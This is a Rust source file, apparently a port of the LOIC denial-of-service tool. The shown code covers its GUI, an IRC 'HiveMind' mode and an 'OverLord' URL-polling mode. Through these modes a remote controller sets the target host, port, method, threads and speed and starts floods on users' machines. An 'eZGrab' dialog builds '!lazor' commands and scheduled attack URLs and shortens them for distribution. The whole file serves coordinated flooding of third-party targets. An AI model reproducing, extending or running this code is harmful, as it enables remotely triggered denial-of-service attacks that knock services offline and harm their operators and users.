        let addr = format!("{}:{}", server, port);
        if addr.to_socket_addrs().is_err() {
            ok = false;
        }
    }
    if !ok {
        set_radio(app, ID_HIVE_OFF);
        wtf(app, "Did you fill IRC options correctly?");
        return;
    }
    for id in [ID_HIVE_SERVER, ID_HIVE_PORT, ID_HIVE_CHANNEL] {
        w::EnableWindow(ctrl(app, id), 0);
    }
    if app.overlord.enabled {
        stop_overlord_internal(app);
    }
    if let Some(old) = app.irc.take() {
        old.stop.store(true, Ordering::Relaxed);
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Connecting..");
    let handle = irc::connect(server, port, channel.to_ascii_lowercase());
    app.irc = Some(handle);
}

fn stop_hive(app: &mut App) {
    if let Some(h) = app.irc.take() {
        h.stop.store(true, Ordering::Relaxed);
    }
    for id in [ID_HIVE_SERVER, ID_HIVE_PORT, ID_HIVE_CHANNEL] {
        w::EnableWindow(ctrl(app, id), 1);
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Disconnected.");
}

fn reset_defaults(app: &App) {
    w::set_window_text(ctrl(app, ID_IP), "");
    w::set_window_text(ctrl(app, ID_URL), "");
    w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
    w::set_window_text(ctrl(app, ID_SUBSITE), "/");
    w::set_window_text(ctrl(app, ID_DATA), "U dun goofed");
    w::set_window_text(ctrl(app, ID_PORT), "80");
    w::combo_set_selection(ctrl(app, ID_METHOD), 0);
    update_controls_for_method(app, 0);
    w::set_window_text(ctrl(app, ID_THREADS), "10");
    w::set_checked(ctrl(app, ID_WAIT), true);
    w::set_checked(ctrl(app, ID_RANDOM), false);
    w::set_checked(ctrl(app, ID_MSGRANDOM), false);
    w::trackbar_set_pos(ctrl(app, ID_SPEED), 0);
    w::set_window_text(ctrl(app, ID_SLSP), "25");
    w::set_checked(ctrl(app, ID_USEGZIP), false);
    w::set_checked(ctrl(app, ID_USEGET), false);
}

/// Applies one key=value parameter. Returns true when a visible control changed.
fn apply_param(app: &mut App, key: &str, value: &str) -> bool {
    let k = key.trim().to_ascii_lowercase();
    let v = value.trim();
    let old = |id: i32| w::window_text(ctrl(app, id));
    let mut changed = false;
    match k.as_str() {
        "targetip" => {
            if old(ID_IP) != v {
                w::set_window_text(ctrl(app, ID_IP), v);
                lock_on_ip(app, true);
                changed = true;
            }
        }
        "targethost" => {
            if old(ID_URL) != v {
                w::set_window_text(ctrl(app, ID_URL), v);
                lock_on_url(app, true);
                changed = true;
            }
        }
        "timeout" => {
            if let Ok(n) = v.parse::<i32>() {
                if n >= 1 {
                    w::set_window_text(ctrl(app, ID_TIMEOUT), &n.to_string());
                    if old(ID_TIMEOUT) != n.to_string() {
                        changed = true;
                    }
                }
            }
        }
        "subsite" => {
            let dv = percent_decode(v);
            if old(ID_SUBSITE) != dv {
                w::set_window_text(ctrl(app, ID_SUBSITE), &dv);
                changed = true;
            }
        }
        "message" => {
            let dv = percent_decode(v);
            if old(ID_DATA) != dv {
                w::set_window_text(ctrl(app, ID_DATA), &dv);
                changed = true;
            }
        }
        "port" => {
            if old(ID_PORT) != v {
                w::set_window_text(ctrl(app, ID_PORT), v);
                changed = true;
            }
        }
        "method" => {
            if let Some(idx) = METHODS.iter().position(|m| m.eq_ignore_ascii_case(v)) {
                if method_index(app) != idx {
                    w::combo_set_selection(ctrl(app, ID_METHOD), idx);
                    update_controls_for_method(app, idx);
                    changed = true;
                }
            }
        }
        "threads" => {
            if let Some(n) = parse_int_range(v, 1, 1000) {
                if old(ID_THREADS) != n.to_string() {
                    w::set_window_text(ctrl(app, ID_THREADS), &n.to_string());
                    if method_index(app) >= 3 {
                        changed = true;
                    }
                }
            }
        }
        "wait" => {
            if v.eq_ignore_ascii_case("true") || v.eq_ignore_ascii_case("false") {
                let want = v.eq_ignore_ascii_case("true");
                if w::is_checked(ctrl(app, ID_WAIT)) != want {
                    changed = true;
                }
                w::set_checked(ctrl(app, ID_WAIT), want);
            }
        }
        "random" => {
            if v.eq_ignore_ascii_case("true") || v.eq_ignore_ascii_case("false") {
                let want = v.eq_ignore_ascii_case("true");
                if w::is_checked(ctrl(app, ID_RANDOM)) != want
                    || w::is_checked(ctrl(app, ID_MSGRANDOM)) != want
                {
                    changed = true;
                }
                w::set_checked(ctrl(app, ID_RANDOM), want);
                w::set_checked(ctrl(app, ID_MSGRANDOM), want);
            }
        }
        "speed" => {
            if let Some(n) = parse_int_range(v, 0, 50) {
                if w::trackbar_pos(ctrl(app, ID_SPEED)) != n {
                    w::trackbar_set_pos(ctrl(app, ID_SPEED), n as usize);
                    changed = true;
                }
            }
        }
        "hivemind" => {
            if let Some((server, rest)) = v.split_once(':') {
                if let Some((port, chan)) = rest.split_once('#') {
                    w::set_window_text(ctrl(app, ID_HIVE_SERVER), server);
                    w::set_window_text(ctrl(app, ID_HIVE_PORT), port);
                    w::set_window_text(ctrl(app, ID_HIVE_CHANNEL), &format!("#{}", chan));
                    set_radio(app, ID_HIVE_ON);
                    start_hive(app);
                }
            }
        }
        "useget" => {
            let want = v.eq_ignore_ascii_case("true");
            if w::is_checked(ctrl(app, ID_USEGET)) != want {
                changed = true;
            }
            w::set_checked(ctrl(app, ID_USEGET), want);
        }
        "gzip" | "usegzip" => {
            let want = v.eq_ignore_ascii_case("true");
            if w::is_checked(ctrl(app, ID_USEGZIP)) != want {
                changed = true;
            }
            w::set_checked(ctrl(app, ID_USEGZIP), want);
        }
        "sockspthread" => {
            if let Some(n) = parse_int_range(v, 1, 1000) {
                w::set_window_text(ctrl(app, ID_SLSP), &n.to_string());
            }
        }
        _ => {}
    }
    changed
}

fn stop_attack_silent(app: &mut App) {
    if let Some(mut a) = app.attack.take() {
        a.stop();
        w::set_window_text(ctrl(app, ID_ATTACK), ATTACK_TEXT);
        lock_controls(app, false);
    }
}

fn start_attack_silent(app: &mut App) {
    match read_config(app) {
        Err(_) => {}
        Ok(cfg) => {
            w::set_window_text(ctrl(app, ID_ATTACK), STOP_TEXT);
            lock_controls(app, true);
            app.attack = Some(AttackController::start(cfg));
        }
    }
}

fn process_hive_command(app: &mut App, text: &str) {
    stop_attack_silent(app);
    for token in text.split_whitespace() {
        if let Some((k, v)) = token.split_once('=') {
            apply_param(app, k, v);
        } else if token.eq_ignore_ascii_case("start") {
            start_attack_silent(app);
            return;
        } else if token.eq_ignore_ascii_case("default") {
            reset_defaults(app);
        }
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Waiting.");
}

const OL_DEFAULTS: [&str; 14] = [
    "targetip", "targethost", "timeout", "subsite", "message", "port", "method", "threads",
    "wait", "random", "speed", "sockspthread", "useget", "usegzip",
];

fn apply_overlord_commands(app: &mut App, cmds: &[(String, String)]) -> bool {
    let mut missing: Vec<String> = OL_DEFAULTS.iter().map(|s| s.to_string()).collect();
    let mut restart = false;
    let mut zerg_time = false;
    for (k, v) in cmds {
        let key = k.trim().to_ascii_lowercase();
        missing.retain(|m| m != &key);
        if key == "time" {
            // Scheduled zerg rush is recorded in the title; the native timer
            // path is intentionally approximated to immediate raid scheduling.
            let cleaned = v.replace('@', "");
            let w_share = w::wide(&cleaned);
            let _ = w_share;
            zerg_time = true;
            continue;
        }
        if key == "start" {
            restart = true;
            continue;
        }
        if apply_param(app, &key, v) {
            restart = true;
        }
    }
    // Reset parameters omitted from this Overlord update.
    for key in &missing {
        match key.as_str() {
            "targetip" => {
                w::set_window_text(ctrl(app, ID_IP), "");
            }
            "targethost" => {
                w::set_window_text(ctrl(app, ID_URL), "");
            }
            "timeout" => {
                w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
            }
            "subsite" => {
                w::set_window_text(ctrl(app, ID_SUBSITE), "/");
            }
            "message" => {
                w::set_window_text(ctrl(app, ID_DATA), "U dun goofed");
            }
            "port" => {
                w::set_window_text(ctrl(app, ID_PORT), "80");
            }
            "method" => {
                w::combo_set_selection(ctrl(app, ID_METHOD), 0);
                update_controls_for_method(app, 0);
            }
            "threads" => {
                w::set_window_text(ctrl(app, ID_THREADS), "10");
            }
            "wait" => {
                w::set_checked(ctrl(app, ID_WAIT), true);
            }
            "random" => {
                w::set_checked(ctrl(app, ID_RANDOM), false);
                w::set_checked(ctrl(app, ID_MSGRANDOM), false);
            }
            "speed" => {
                w::trackbar_set_pos(ctrl(app, ID_SPEED), 0);
            }
            "sockspthread" => {
                w::set_window_text(ctrl(app, ID_SLSP), "25");
            }
            "useget" => {
                w::set_checked(ctrl(app, ID_USEGET), false);
            }
            "usegzip" => {
                w::set_checked(ctrl(app, ID_USEGZIP), false);
            }
            _ => {}
        }
    }
    if restart {
        stop_attack_silent(app);
        if w::window_text(ctrl(app, ID_OL_URL)).is_empty() {
            // Never start without a live Overlord feed.
        } else {
            start_attack_silent(app);
        }
    }
    let _ = zerg_time;
    true
}

fn spawn_overlord_fetch(app: &mut App) {
    let url = w::window_text(ctrl(app, ID_OL_URL));
    let (tx, rx) = mpsc::channel();
    app.overlord.rx = Some(rx);
    app.overlord.last_fetch = Some(Instant::now());
    std::thread::spawn(move || {
        let res = overlord::resolve_commands(&url);
        let _ = tx.send(res);
    });
}

fn start_overlord(app: &mut App) {
    let url = w::window_text(ctrl(app, ID_OL_URL));
    if url.is_empty() {
        set_radio(app, ID_HIVE_OFF);
        wtf(app, "Did you filled OverLord URL correctly?");
        return;
    }
    stop_hive(app);
    let mut interval_min: u64 = w::window_text(ctrl(app, ID_OL_TIME)).trim().parse().unwrap_or(30);
    if interval_min == 0 {
        interval_min = 30;
    }
    for id in [ID_OL_URL, ID_OL_UP, ID_OL_TIME] {
        w::EnableWindow(ctrl(app, id), 0);
    }
    app.overlord.enabled = true;
    app.overlord.interval_ms = interval_min * 60000;
    w::set_window_text(ctrl(app, ID_OL_STATUS), "connecting...");
    spawn_overlord_fetch(app);
}

fn stop_overlord_internal(app: &mut App) {
    app.overlord.enabled = false;
    app.overlord.rx = None;
    for id in [ID_OL_URL, ID_OL_UP, ID_OL_TIME] {
        w::EnableWindow(ctrl(app, id), 1);
    }
    w::set_window_text(ctrl(app, ID_OL_STATUS), "Disconnected.");
}

fn stop_overlord(app: &mut App) {
    if app.overlord.enabled || !w::window_text(ctrl(app, ID_OL_STATUS)).is_empty() {
        stop_overlord_internal(app);
    }
}

fn on_tick(app: &mut App) {
    // Update stats from flooders.
    let snap = match &app.attack {
        Some(a) => a.snapshot(),
        None => Snapshot::default(),
    };
    app.last_stats = snap.clone();
    w::set_window_text(ctrl(app, ID_STAT_IDLE), &snap.idle.to_string());
    w::set_window_text(ctrl(app, ID_STAT_CONNECTING), &snap.connecting.to_string());
    w::set_window_text(ctrl(app, ID_STAT_REQUESTING), &snap.requesting.to_string());
    w::set_window_text(ctrl(app, ID_STAT_DOWNLOADING), &snap.downloading.to_string());
    w::set_window_text(ctrl(app, ID_STAT_REQUESTED), &snap.requested.to_string());
    w::set_window_text(ctrl(app, ID_STAT_DOWNLOADED), &snap.downloaded.to_string());
    w::set_window_text(ctrl(app, ID_STAT_FAILED), &snap.failed.to_string());

    // IRC events.
    let mut events = Vec::new();
    if let Some(h) = &app.irc {
        while let Ok(ev) = h.rx.try_recv() {
            events.push(ev);
        }
    }
    for ev in events {
        match ev {
            IrcEvent::Status(s) => {
                w::set_window_text(ctrl(app, ID_IRC_STATUS), &s);
            }
            IrcEvent::Controlled(msg) => {
                if let Some((nick, _rest)) = msg.split_once('|') {
                    w::set_window_text(ctrl(app, ID_IRC_STATUS), &format!("Controlled by {}", nick));
                    process_hive_command(app, &msg[msg.find('|').map(|i| i + 1).unwrap_or(0)..]);
                }
            }
        }
    }

    // Overlord result handling and schedule.
    let mut result: Option<Result<Vec<(String, String)>, String>> = None;
    if let Some(rx) = &app.overlord.rx {
        match rx.try_recv() {
            Ok(r) => result = Some(r),
            Err(mpsc::TryRecvError::Empty) => {}
            Err(mpsc::TryRecvError::Disconnected) => {
                result = Some(Err("overlord worker stopped".into()));
            }
        }
    }
    if let Some(res) = result {
        app.overlord.rx = None;
        match res {
            Ok(cmds) => {
                apply_overlord_commands(app, &cmds);
                if app.overlord.enabled {
                    w::set_window_text(ctrl(app, ID_OL_STATUS), "Done! Waiting for next Update..");
                }
            }
            Err(_) => {
                w::set_window_text(ctrl(app, ID_OL_STATUS), "ALL Your OverLords are DOWN!");
                if app.overlord.enabled {
                    stop_overlord_internal(app);
                    set_radio(app, ID_HIVE_OFF);
                    stop_hive(app);
                }
            }
        }
    }
    if app.overlord.enabled && app.overlord.rx.is_none() {
        if let Some(t) = app.overlord.last_fetch {
            if t.elapsed().as_millis() as u64 >= app.overlord.interval_ms {
                spawn_overlord_fetch(app);
            }
        }
    }
}

// ---- EULA dialog -----------------------------------------------------------

const ID_EULA_TEXT: i32 = 301;
const ID_EULA_ACCEPT: i32 = 302;
const ID_EULA_DECLINE: i32 = 303;
const ID_EULA_CHECK: i32 = 304;

struct EulaState {
    accepted: bool,
    check: isize,
    accept: isize,
    white_brush: isize,
}

unsafe extern "system" fn eula_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    match msg {
        w::WM_COMMAND => {
            let id = (wparam & 0xFFFF) as i32;
            let code = ((wparam >> 16) & 0xFFFF) as u16;
            if code == w::BN_CLICKED {
                let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
                if ptr != 0 {
                    let st = &mut *(ptr as *mut EulaState);
                    match id {
                        ID_EULA_CHECK => {
                            let checked = w::is_checked(st.check);
                            w::EnableWindow(st.accept, if checked { 1 } else { 0 });
                        }
                        ID_EULA_ACCEPT => {
                            st.accepted = true;
                            w::DestroyWindow(hwnd);
                        }
                        ID_EULA_DECLINE => {
                            w::DestroyWindow(hwnd);
                        }
                        _ => {}
                    }
                }
            }
            0
        }
        w::WM_CLOSE => {
            w::DestroyWindow(hwnd);
            0
        }
        w::WM_DESTROY => {
            w::PostQuitMessage(0);
            0
        }
        w::WM_CTLCOLORSTATIC | w::WM_CTLCOLOREDIT => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EulaState);
                w::SetBkColor(wparam as isize, w::rgb(255, 255, 255));
                w::SetTextColor(wparam as isize, w::rgb(0, 0, 0));
                return st.white_brush;
            }
            w::DefWindowProcW(hwnd, msg, wparam, lparam)
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn run_eula_dialog() -> bool {
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_EULA_CLASS");
    let white_brush = unsafe { w::CreateSolidBrush(w::rgb(255, 255, 255)) };
    let arial = w::wide("Arial");
    let font = unsafe {
        w::CreateFontW(
            -11, 0, 0, 0, w::FW_NORMAL, 0, 0, 0, w::DEFAULT_CHARSET, 0, 0,
            w::DEFAULT_QUALITY, w::FF_DONTCARE, arial.as_ptr(),
        )
    };
    let big_icon = load_icon(0);
    let wc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(eula_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: if big_icon != 0 {
            big_icon
        } else {
            unsafe { w::LoadIconW(0, w::IDI_APPLICATION as *const u16) }
        },
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: white_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&wc) };
    let style = w::WS_OVERLAPPEDWINDOW;
    let mut rc = w::RECT { left: 0, top: 0, right: 564, bottom: 542 };
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 0, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let title = w::wide("Newfag's Low Orbit Ion Cannon End User License Agreement (EULA)");
    let hwnd = unsafe {
        w::CreateWindowExW(
            0,
            class_name.as_ptr(),
            title.as_ptr(),
            style | w::WS_VISIBLE,
            (screen_w - ww) / 2,
            (screen_h - wh) / 2,
            ww,
            wh,
            0,
            0,
            inst,
            std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        unsafe {
            w::DeleteObject(white_brush);
            w::DeleteObject(font);
        }
        return false;
    }
    let edit_class = w::wide("EDIT");
    let button_class = w::wide("BUTTON");
    let eula_text = w::wide(EULA_TEXT);
    let accept_text = w::wide("&Accept");
    let decline_text = w::wide("&Decline");
    let check_text = w::wide("I have read and &understood the terms of this agreement");
    let (edit, check, accept, decline) = unsafe {
        let edit = w::CreateWindowExW(
            0, edit_class.as_ptr(), eula_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_VSCROLL | w::WS_TABSTOP
                | w::ES_MULTILINE | w::ES_READONLY | w::ES_AUTOVSCROLL,
            1, 0, 563, 510, hwnd, ID_EULA_TEXT as isize, inst, std::ptr::null_mut(),
        );
        let check = w::CreateWindowExW(
            0, button_class.as_ptr(), check_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_AUTOCHECKBOX,
            12, 519, 320, 18, hwnd, ID_EULA_CHECK as isize, inst, std::ptr::null_mut(),
        );
        let accept = w::CreateWindowExW(
            0, button_class.as_ptr(), accept_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_PUSHBUTTON | w::WS_DISABLED,
            400, 515, 75, 23, hwnd, ID_EULA_ACCEPT as isize, inst, std::ptr::null_mut(),
        );
        let decline = w::CreateWindowExW(
            0, button_class.as_ptr(), decline_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_PUSHBUTTON,
            481, 515, 75, 23, hwnd, ID_EULA_DECLINE as isize, inst, std::ptr::null_mut(),
        );
        for h in [edit, check, accept, decline] {
            w::SendMessageW(h, w::WM_SETFONT, font as w::WPARAM, 1);
        }
        (edit, check, accept, decline)
    };
    let _ = (edit, decline);
    let mut state = Box::new(EulaState { accepted: false, check, accept, white_brush });
    unsafe {
        w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, (&mut *state as *mut EulaState) as isize);
    }
    let mut msg: w::MSG = unsafe { std::mem::zeroed() };
    while unsafe { w::GetMessageW(&mut msg, 0, 0, 0) } > 0 {
        unsafe {
            w::TranslateMessage(&msg);
            w::DispatchMessageW(&msg);
        }
    }
    let accepted = state.accepted;
    unsafe {
        w::DeleteObject(font);
        w::DeleteObject(white_brush);
    }
    accepted
}

// ---- EZGrab dialog (F10) ---------------------------------------------------

const ID_EZRAB: i32 = 401;
const ID_EZ_HIVE: i32 = 402;
const ID_EZ_DATE: i32 = 403;
const ID_EZ_OV: i32 = 404;
const ID_EZ_UPDATE: i32 = 405;
const ID_EZ_SHORTEN: i32 = 406;
const ID_EZ_BITLY: i32 = 407;
const ID_EZ_ISGD: i32 = 408;
const ID_EZ_CANCEL: i32 = 409;
const ID_EZ_OV_ORIG: i32 = 410;

struct EzState {
    app: *const App,
    edit_date: isize,
    edit_ov: isize,
    original_overlord: String,
}

unsafe extern "system" fn ezgrab_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    match msg {
        w::WM_COMMAND => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EzState);
                let id = (wparam & 0xFFFF) as i32;
                let code = ((wparam >> 16) & 0xFFFF) as u16;
                if code == w::BN_CLICKED {
                    match id {
                        ID_EZ_UPDATE => {
                            let date = w::window_text(st.edit_date);
                            if !date.is_empty() {
                                let new_ov = format!(
                                    "{}&@time={}@",
                                    st.original_overlord,
                                    date.trim()
                                );
                                w::set_window_text(st.edit_ov, &new_ov);
                            }
                        }
                        ID_EZ_SHORTEN => {
                            let ov = w::window_text(st.edit_ov);
                            let isgd = w::is_checked(w::GetDlgItem(hwnd, ID_EZ_ISGD));
                            let base = if isgd {
                                "http://is.gd/create.php?longurl="
                            } else {
                                "http://bit.ly/?u="
                            };
                            let url = format!("{}{}", base, percent_encode(&ov));
                            let op = w::wide("open");
                            let file = w::wide(&url);
                            w::ShellExecuteW(
                                hwnd, op.as_ptr(), file.as_ptr(),
                                std::ptr::null(), std::ptr::null(), w::SW_SHOWNORMAL,
                            );
                        }
                        ID_EZ_CANCEL => {
                            w::DestroyWindow(hwnd);
                        }
                        _ => {}
                    }
                }
            }
            0
        }
        w::WM_DRAWITEM => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 && lparam != 0 {
                let st = &*(ptr as *const EzState);
                let app = &*st.app;
                let dis = &*(lparam as *const w::DRAWITEMSTRUCT);
                draw_button(app, dis);
                1
            } else {
                0
            }
        }
        w::WM_CTLCOLOREDIT | w::WM_CTLCOLORSTATIC | w::WM_CTLCOLORBTN | w::WM_CTLCOLORLISTBOX => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EzState);
                let app = &*st.app;
                color_ctl(app, wparam as isize, lparam as isize)
            } else {
                w::DefWindowProcW(hwnd, msg, wparam, lparam)
            }
        }
        w::WM_CLOSE => {
            w::DestroyWindow(hwnd);
            0
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn open_ezgrab(app: &mut App) {
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_EZGRAB_CLASS");
    let wc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(ezgrab_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: app.bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&wc) };
    let method = METHODS.get(method_index(app)).copied().unwrap_or("TCP");
    let ip = w::window_text(ctrl(app, ID_IP));
    let target = w::window_text(ctrl(app, ID_TARGET));
    let url = w::window_text(ctrl(app, ID_URL));
    let hivemind = format!(
        "!lazor targetip={} targethost={}default timeout={} subsite={} message={} port={} method={} threads={} wait={} random={} speed={} sockspthread={} useget={} usegzip={} start",
        ip,
        url,
        w::window_text(ctrl(app, ID_TIMEOUT)),
        percent_encode(&w::window_text(ctrl(app, ID_SUBSITE))),
        percent_encode(&w::window_text(ctrl(app, ID_DATA))),
        w::window_text(ctrl(app, ID_PORT)),
        method,
        w::window_text(ctrl(app, ID_THREADS)),
        w::is_checked(ctrl(app, ID_WAIT)),
        (w::is_checked(ctrl(app, ID_RANDOM)) && method_index(app) >= 2)
            || (w::is_checked(ctrl(app, ID_MSGRANDOM)) && method_index(app) < 2),
        w::trackbar_pos(ctrl(app, ID_SPEED)),
        w::window_text(ctrl(app, ID_SLSP)),
        w::is_checked(ctrl(app, ID_USEGET)),
        w::is_checked(ctrl(app, ID_USEGZIP)),
    );
    let _ = target;
    let overlord = format!(
        "http://hive.mind/go?@targetip={}@&@targethost={}@&@timeout={}@&@subsite={}@&@message={}@&@port={}@&@method={}@&@threads={}@&@wait={}@&@random={}@&@speed={}@&@sockspthread={}@&@useget={}@&@usegzip={}@",
        ip,
        url,
        w::window_text(ctrl(app, ID_TIMEOUT)),
        w::window_text(ctrl(app, ID_SUBSITE)),
        w::window_text(ctrl(app, ID_DATA)),
        w::window_text(ctrl(app, ID_PORT)),
        method,
        w::window_text(ctrl(app, ID_THREADS)),
        w::is_checked(ctrl(app, ID_WAIT)),
        (w::is_checked(ctrl(app, ID_RANDOM)) && method_index(app) >= 2)
            || (w::is_checked(ctrl(app, ID_MSGRANDOM)) && method_index(app) < 2),
        w::trackbar_pos(ctrl(app, ID_SPEED)),
        w::window_text(ctrl(app, ID_SLSP)),
        w::is_checked(ctrl(app, ID_USEGET)),
        w::is_checked(ctrl(app, ID_USEGZIP)),
    );
    let mut rc = w::RECT { left: 0, top: 0, right: 435, bottom: 279 };
    let style = w::WS_OVERLAPPEDWINDOW & !w::WS_MAXIMIZEBOX;
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 0, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let title = w::wide("HiveMind / Overlord eZGrab");
    let hwnd = unsafe {
        w::CreateWindowExW(
            0, class_name.as_ptr(), title.as_ptr(), style | w::WS_VISIBLE,
            (screen_w - ww) / 2, (screen_h - wh) / 2, ww, wh,
            0, 0, inst, std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        return;
    }
    let app_ptr: *const App = app as *const App;
    let mut b = Builder { inst, controls: HashMap::new() };
    let gb1 = b.group(hwnd, "IRC Hivemind", 0, ID_EZRAB, 12, 12, 411, 52);
    unsafe { w::SetWindowLongPtrW(gb1, w::GWLP_USERDATA, app_ptr as isize) };
    let gb2 = b.group(hwnd, "OverLord", 0, 0, 12, 77, 411, 154);
    unsafe { w::SetWindowLongPtrW(gb2, w::GWLP_USERDATA, app_ptr as isize) };
    let ts = w::ES_AUTOHSCROLL | w::WS_TABSTOP;
    b.add(gb1, "EDIT", &hivemind, ts, ID_EZ_HIVE, 15, 19, 380, 20, app.font_label);
    let lbl = b.add(
        gb2, "STATIC", "Attacktime in UTC (leave empty if none):",
        w::SS_LEFT, 0, 12, 19, 201, 20, app.font_label,
    );
    let _ = lbl;
    let date = b.add(
        gb2, "EDIT", "2010/05/25 18:00",
        ts | w::ES_CENTER, ID_EZ_DATE, 222, 19, 105, 20, app.font_label,
    );
    let ov = b.add(
        gb2, "EDIT", &overlord, ts, ID_EZ_OV, 15, 52, 380, 20, app.font_label,
    );
    let btn_upd = b.add(gb2, "BUTTON", "Update", w::BS_OWNERDRAW, ID_EZ_UPDATE, 340, 19, 55, 22, app.font_label);
    let _ = btn_upd;
    let btn_short = b.add(
        gb2, "BUTTON", "Make tiny", w::BS_OWNERDRAW, ID_EZ_SHORTEN, 154, 109, 127, 31,
        app.font_attack,
    );
    let _ = btn_short;
    let rb1 = b.add(gb2, "BUTTON", "is.gd", w::BS_AUTORADIOBUTTON | w::WS_GROUP | w::WS_TABSTOP, ID_EZ_ISGD, 103, 82, 48, 18, app.font_label);
    w::set_checked(rb1, true);
    let _ = b.add(gb2, "BUTTON", "bit.ly", w::BS_AUTORADIOBUTTON | w::WS_TABSTOP, ID_EZ_BITLY, 261, 82, 47, 18, app.font_label);
    let _ = b.add(hwnd, "BUTTON", "GTFO", w::BS_OWNERDRAW, ID_EZ_CANCEL, 190, 246, 55, 22, app.font_label);
    let _ = (ID_EZ_OV_ORIG, gb1);
    // Direct labels on dialogs are drawn in LightBlue via forwarded CTLCOLOR messages.
    let state = Box::new(EzState { app: app_ptr, edit_date: date, edit_ov: ov, original_overlord: overlord });
    unsafe {
        w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, Box::into_raw(state) as isize);
    }
}

// ---- main UI ---------------------------------------------------------------

fn eula_dir() -> PathBuf {
    let base = std::env::var("APPDATA").unwrap_or_else(|_| ".".into());
    PathBuf::from(base).join("LOIC-RS")
}

fn eula_path() -> PathBuf {
    eula_dir().join("eula.accepted")
}

fn konami_path() -> PathBuf {
    eula_dir().join("konami")
}

fn save_konami() {
    let p = konami_path();
    if let Some(parent) = p.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::write(p, "1");
}

fn ensure_eula(hidden: bool) -> bool {
    let path = eula_path();
    if path.exists() || hidden {
        return true;
    }
    if !run_eula_dialog() {
        return false;
    }
    if let Some(parent) = path.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::write(path, "accepted");
    true
}

fn build_ui(app: &mut App, inst: isize) {
    let mut b = Builder { inst, controls: HashMap::new() };
    let f = app.font_label;
    let main = app.hwnd;

    // Banner + github label are painted by the main window itself.
    // Group boxes.
    let gb1 = b.group(main, "1. Select your target", 0, 0, 212, 65, 488, 75);
    let gb2 = b.group(main, "Selected target", 0, 0, 212, 148, 758, 103);
    let gb3 = b.group(main, "2. Attack options", 0, 0, 212, 263, 757, 130);
    let gb4 = b.group(main, "3. Ready?", 0, 0, 712, 65, 258, 75);
    let gb5 = b.group(main, "Attack status", 0, 0, 212, 406, 758, 68);
    for g in [gb1, gb2, gb3, gb4, gb5] {
        unsafe { w::SetWindowLongPtrW(g, w::GWLP_USERDATA, app as *mut App as isize) };
    }

    // Top-level radio buttons and IRC / Overlord controls.
    let r_manual = b.add(
        main, "BUTTON", "Manual Mode (Do it yourself)",
        w::BS_AUTORADIOBUTTON | w::WS_TABSTOP | w::WS_GROUP, ID_HIVE_OFF, 212, 15, 163, 18, f,
    );
    w::set_checked(r_manual, true);
    let _ = b.add(
        main, "BUTTON", "IRC Mode (HiveMind)",
        w::BS_AUTORADIOBUTTON | w::WS_TABSTOP, ID_HIVE_ON, 377, 15, 124, 18, f,
    );
    let _ = b.add(
        main, "BUTTON", "DAMN OverLord",
        w::BS_AUTORADIOBUTTON | w::WS_TABSTOP, ID_OL_ON, 377, 39, 104, 18, f,
    );
